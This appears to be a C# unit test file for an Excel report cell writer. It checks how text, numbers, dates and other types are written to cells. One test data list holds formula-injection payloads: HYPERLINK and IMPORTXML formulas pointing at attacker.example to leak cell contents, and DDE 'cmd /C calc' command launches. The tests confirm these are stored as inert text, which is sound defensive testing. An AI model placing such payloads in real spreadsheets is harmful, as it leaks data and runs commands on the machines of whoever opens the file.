using System.Globalization;
using System.IO.Compression;
using System.Text.RegularExpressions;
using ClosedXML.Excel;

namespace AspNet.Core.ReportForge.Excel.Tests;

public sealed class CellValueWriterTests
{
    private static readonly CellWriteRules Defaults = CellWriteRules.From(new ExcelReportOptions());

    /// <summary>Writes one value into A1, saves, reopens, and returns what a reader of the file sees.</summary>
    private static Written Write(object? value, CellWriteRules? rules = null, Action<IXLCell>? prepare = null)
    {
        using var wb = new XLWorkbook();
        var cell = wb.AddWorksheet("S").Cell("A1");
        prepare?.Invoke(cell);
        new CellValueWriter(rules ?? Defaults).Write(cell, value);

        var bytes = Xlsx.Save(wb);
        using var zip = new ZipArchive(new MemoryStream(bytes));
        var sheetXml = Xlsx.Read(zip, "xl/worksheets/sheet1.xml");
        var reopened = new XLWorkbook(new MemoryStream(bytes));   // kept open: the test reads its cell afterwards
        return new Written(reopened.Worksheet(1).Cell("A1"), sheetXml, reopened);
    }

    private sealed record Written(IXLCell Cell, string SheetXml, XLWorkbook Workbook)
    {
        // A formula in the sheet XML is an <f> element, whatever the namespace prefix.
        public bool HasFormulaElement => Regex.IsMatch(SheetXml, @"<(\w+:)?f[ >/]");
    }

    private static CellWriteRules With(DecimalPolicy? decimals = null, DateTimeOffsetPolicy? offsets = null,
        FormulaInjectionPolicy? formulas = null, bool truncate = false) => new(
        decimals ?? DecimalPolicy.NumberOrText, offsets ?? DateTimeOffsetPolicy.PreserveWallClock,
        formulas ?? FormulaInjectionPolicy.TreatAsText, truncate);

    // ---- text and formula injection ----------------------------------------------------------------------------------

    public static TheoryData<string> Injection => new()
    {
        "=1+1", "=HYPERLINK(\"http://attacker.example/?\"&A2,\"click\")", "=cmd|' /C calc'!A0", "+cmd|' /C calc'!A0",
        "-2+3", "@SUM(1+1)*cmd|' /C calc'!A0", "\t=1+1", "\n=1+1", "=IMPORTXML(\"http://attacker.example\",\"//a\")",
        "=DDE(\"cmd\";\"/C calc\";\"!A0\")", "=1+1\n=2+2",
    };

    [Theory]
    [MemberData(nameof(Injection))]
    public void Text_that_looks_like_a_formula_is_written_as_text_and_never_as_a_formula(string value)
    {
        var written = Write(value);

        Assert.False(written.HasFormulaElement, "the sheet must have no formula element");
        Assert.False(written.Cell.HasFormula);
        Assert.Equal(XLDataType.Text, written.Cell.DataType);
        Assert.Equal(value, written.Cell.GetString());
        Assert.True(written.Cell.Style.IncludeQuotePrefix, "the quote prefix keeps Excel from making it a formula when edited");
    }

    [Theory]
    [InlineData("hello")]
    [InlineData("")]
    [InlineData("a=b")]
    [InlineData("1+1")]
    [InlineData("Total: -5")]
    public void Ordinary_text_gets_no_quote_prefix(string value)
    {
        var written = Write(value);

        Assert.Equal(value, written.Cell.GetString());
        Assert.False(written.Cell.Style.IncludeQuotePrefix);
    }

    [Fact]
    public void A_cell_that_was_prefixed_by_the_template_loses_the_prefix_for_ordinary_text()
    {
        var written = Write("plain", prepare: c => c.Style.IncludeQuotePrefix = true);

        Assert.False(written.Cell.Style.IncludeQuotePrefix);
    }

    [Fact]
    public void Formulas_from_data_are_possible_only_when_the_unsafe_policy_is_chosen()
    {
        var unsafeRules = With(formulas: FormulaInjectionPolicy.UnsafeAllowFormulas);

        var equals = Write("=1+1", unsafeRules);
        var plus = Write("+1+1", unsafeRules);

        Assert.True(equals.Cell.HasFormula);
        Assert.Equal("1+1", equals.Cell.FormulaA1);
        Assert.False(plus.Cell.HasFormula);       // only '=' is a formula; the rest stay text even then
        Assert.Equal("+1+1", plus.Cell.GetString());
    }

    [Theory]
    [InlineData("a\r\nb", "a\nb")]
    [InlineData("a\rb", "a\nb")]
    [InlineData("\r=1+1", "\n=1+1")]
    public void Line_breaks_are_written_as_excel_writes_them(string value, string expected)
    {
        var written = Write(value);

        Assert.Equal(expected, written.Cell.GetString());
        Assert.False(written.HasFormulaElement);
    }

    [Fact]
    public void Text_of_the_longest_size_a_cell_can_hold_is_written()
    {
        var text = new string('x', ExcelLimits.MaxCellText);

        Assert.Equal(text, Write(text).Cell.GetString());
    }

    [Fact]
    public void Longer_text_fails_by_default_and_is_cut_for_previews()
    {
        var text = new string('x', ExcelLimits.MaxCellText + 1);

        var error = Assert.Throws<ReportLimitExceededException>(() => Write(text));
        Assert.Contains("S!A1", error.Limit);
        Assert.Equal(ExcelLimits.MaxCellText, Write(text, With(truncate: true)).Cell.GetString().Length);
    }

    [Theory]
    [InlineData("a\u0001b")]
    [InlineData("lone surrogate \uD800 here")]
    [InlineData("tab\tnew\nline\nend")]
    [InlineData("<script>alert(1)</script> & \"quotes\"")]
    public void Characters_that_are_awkward_in_xml_still_give_a_file_that_opens(string value)
    {
        Assert.Equal(value, Write(value).Cell.GetString());
    }

    // ---- decimals ----------------------------------------------------------------------------------------------------

    [Theory]
    [InlineData("0")]
    [InlineData("0.1")]
    [InlineData("1.5")]
    [InlineData("-1234.56")]
    [InlineData("123456789012345")]         // 15 digits
    [InlineData("1234567.89012345")]        // 15 digits with a fraction
    [InlineData("1000000000000000000")]     // large, but one significant digit
    public void A_decimal_with_no_more_than_15_digits_is_a_number_with_nothing_lost(string literal)
    {
        var value = decimal.Parse(literal, CultureInfo.InvariantCulture);

        var written = Write(value);

        Assert.Equal(XLDataType.Number, written.Cell.DataType);
        Assert.Equal(value, (decimal)written.Cell.GetDouble());
    }

    [Theory]
    [InlineData("1234567890.12345678")]
    [InlineData("-1234567890.12345678")]
    [InlineData("1234567890123456")]        // 16 digits: Excel would show 15
    [InlineData("79228162514264337593543950335")]
    public void A_decimal_with_more_digits_is_kept_in_full_as_text_by_default(string literal)
    {
        var value = decimal.Parse(literal, CultureInfo.InvariantCulture);

        var written = Write(value);

        Assert.Equal(XLDataType.Text, written.Cell.DataType);
        Assert.Equal(value.ToString(CultureInfo.InvariantCulture), written.Cell.GetString());
        Assert.False(written.Cell.Style.IncludeQuotePrefix);
    }

    [Fact]
    public void The_throw_policy_fails_with_an_error_that_does_not_contain_the_amount()
    {
        var error = Assert.Throws<ReportModelException>(() => Write(1234567890.12345678m, With(decimals: DecimalPolicy.Throw)));

        Assert.Contains("S!A1", error.Message);
        Assert.DoesNotContain("1234567890", error.Message);
    }

    [Fact]
    public void The_round_policy_always_gives_a_number()
    {
        var written = Write(1234567890.12345678m, With(decimals: DecimalPolicy.RoundToDouble));

        Assert.Equal(XLDataType.Number, written.Cell.DataType);
        Assert.Equal(1234567890.12346, written.Cell.GetDouble(), 4);   // the file keeps 15 significant digits
    }

    [Fact]
    public void The_number_format_of_the_template_cell_is_kept_for_numbers()
    {
        var written = Write(1234.5m, prepare: c => c.Style.NumberFormat.Format = "#,##0.00");

        Assert.Equal("#,##0.00", written.Cell.Style.NumberFormat.Format);
    }

    // ---- other numbers -----------------------------------------------------------------------------------------------

    [Fact]
    public void Whole_numbers_of_every_size_are_numbers_while_they_are_exact()
    {
        foreach (var value in new object[] { (sbyte)-5, (byte)5, (short)-300, (ushort)300, 42, 42u, 42L, 42UL, -999_999_999_999_999L, 999_999_999_999_999L })
        {
            var written = Write(value);
            Assert.Equal(XLDataType.Number, written.Cell.DataType);
            Assert.Equal(Convert.ToDouble(value, CultureInfo.InvariantCulture), written.Cell.GetDouble());
        }
    }

    [Theory]
    [InlineData(1_000_000_000_000_000L)]
    [InlineData(-1_000_000_000_000_000L)]
    [InlineData(9_007_199_254_740_993L)]
    [InlineData(long.MaxValue)]
    [InlineData(long.MinValue)]
    public void A_whole_number_beyond_what_a_double_holds_follows_the_decimal_policy(long value)
    {
        Assert.Equal(value.ToString(CultureInfo.InvariantCulture), Write(value).Cell.GetString());
        Assert.Throws<ReportModelException>(() => Write(value, With(decimals: DecimalPolicy.Throw)));
        Assert.Equal(XLDataType.Number, Write(value, With(decimals: DecimalPolicy.RoundToDouble)).Cell.DataType);
    }

    [Fact]
    public void The_largest_unsigned_number_is_kept_as_text()
    {
        Assert.Equal(ulong.MaxValue.ToString(CultureInfo.InvariantCulture), Write(ulong.MaxValue).Cell.GetString());
    }

    [Theory]
    [InlineData(double.NaN)]
    [InlineData(double.PositiveInfinity)]
    [InlineData(double.NegativeInfinity)]
    public void A_number_excel_cannot_hold_is_an_error(double value)
    {
        Assert.Throws<ReportModelException>(() => Write(value));
        Assert.Throws<ReportModelException>(() => Write((float)value));
    }

    [Fact]
    public void A_float_is_written_as_the_number_it_was_typed_as()
    {
        Assert.Equal(0.1, Write(0.1f).Cell.GetDouble());
        Assert.Equal(1.5, Write(1.5).Cell.GetDouble());
    }

    // ---- dates and times ---------------------------------------------------------------------------------------------

    [Fact]
    public void A_date_in_a_general_cell_gets_a_readable_format_and_keeps_its_value()
    {
        var day = Write(new DateTime(2026, 12, 13));
        var moment = Write(new DateTime(2026, 12, 13, 14, 30, 5));

        Assert.Equal("yyyy-mm-dd", day.Cell.Style.NumberFormat.Format);
        Assert.Equal(new DateTime(2026, 12, 13), day.Cell.GetDateTime());
        Assert.Equal("yyyy-mm-dd hh:mm:ss", moment.Cell.Style.NumberFormat.Format);
        Assert.Equal(new DateTime(2026, 12, 13, 14, 30, 5), moment.Cell.GetDateTime());
    }

    [Fact]
    public void A_date_keeps_the_format_the_template_designer_chose()
    {
        var written = Write(new DateTime(2026, 12, 13), prepare: c => c.Style.NumberFormat.Format = "dd/mm/yyyy");

        Assert.Equal("dd/mm/yyyy", written.Cell.Style.NumberFormat.Format);
    }

    [Theory]
    [InlineData(1899, 12, 31)]
    [InlineData(1900, 2, 28)]
    [InlineData(1, 1, 1)]
    public void A_date_before_march_1900_is_written_as_text_because_excel_would_be_a_day_out(int year, int month, int day)
    {
        var value = new DateTime(year, month, day, 13, 0, 0);

        var written = Write(value);

        Assert.Equal(XLDataType.Text, written.Cell.DataType);
        Assert.Equal(value.ToString("yyyy-MM-dd HH:mm:ss", CultureInfo.InvariantCulture), written.Cell.GetString());
    }

    [Fact]
    public void The_first_safe_date_is_a_real_date()
    {
        Assert.Equal(XLDataType.DateTime, Write(new DateTime(1900, 3, 1)).Cell.DataType);
    }

    [Fact]
    public void A_date_with_an_offset_is_written_as_its_wall_clock_or_in_utc_as_chosen()
    {
        var value = new DateTimeOffset(2026, 12, 13, 23, 30, 0, TimeSpan.FromHours(6));

        var wall = Write(value);
        var utc = Write(value, With(offsets: DateTimeOffsetPolicy.ConvertToUtc));

        Assert.Equal(new DateTime(2026, 12, 13, 23, 30, 0), wall.Cell.GetDateTime());
        Assert.Equal(new DateTime(2026, 12, 13, 17, 30, 0), utc.Cell.GetDateTime());
    }

    [Fact]
    public void Date_only_and_time_values_are_written_as_dates_and_times()
    {
        Assert.Equal(new DateTime(2026, 12, 13), Write(new DateOnly(2026, 12, 13)).Cell.GetDateTime());

        var time = Write(new TimeOnly(13, 45, 10));
        Assert.Equal("hh:mm:ss", time.Cell.Style.NumberFormat.Format);
        Assert.Equal(new TimeSpan(13, 45, 10), time.Cell.Value.GetTimeSpan());

        var span = Write(TimeSpan.FromHours(30));
        Assert.Equal("[h]:mm:ss", span.Cell.Style.NumberFormat.Format);
        Assert.Equal(TimeSpan.FromHours(30), span.Cell.Value.GetTimeSpan());
    }

    // ---- everything else ---------------------------------------------------------------------------------------------

    public enum Colour { Red, Green }

    [Fact]
    public void Booleans_enums_guids_and_characters_have_a_plain_form()
    {
        var id = Guid.Parse("0f8fad5b-d9cb-469f-a165-70867728950e");

        Assert.True(Write(true).Cell.GetBoolean());
        Assert.Equal("Green", Write(Colour.Green).Cell.GetString());
        Assert.Equal(id.ToString(), Write(id).Cell.GetString());
        Assert.Equal("x", Write('x').Cell.GetString());
    }

    [Fact]
    public void Null_empties_the_cell_and_keeps_its_style()
    {
        var written = Write(null, prepare: c => { c.Value = "template text"; c.Style.Font.Bold = true; });

        Assert.True(written.Cell.IsEmpty(XLCellsUsedOptions.Contents));
        Assert.True(written.Cell.Style.Font.Bold);
    }

    [Theory]
    [InlineData("object")]
    [InlineData("bytes")]
    [InlineData("list")]
    public void A_type_with_no_cell_form_is_an_error_that_names_the_type_and_not_the_value(string kind)
    {
        object value = kind switch
        {
            "object" => new Uri("http://secret.example/token=abc123"),
            "bytes" => new byte[] { 1, 2, 3 },
            _ => new List<string> { "abc123" },
        };

        var error = Assert.Throws<ReportModelException>(() => Write(value));

        Assert.Contains("S!A1", error.Message);
        Assert.Contains(value.GetType().Name, error.Message);
        Assert.DoesNotContain("abc123", error.Message);
    }

    [Fact]
    public void Writing_a_model_value_never_produces_a_formula_for_any_type()
    {
        foreach (var value in new object?[] { "=1", 1, 1.5, 1.5m, true, DateTime.UtcNow, DateTimeOffset.UtcNow, TimeSpan.Zero, Colour.Red, Guid.NewGuid(), null })
            Assert.False(Write(value).HasFormulaElement);
    }
}
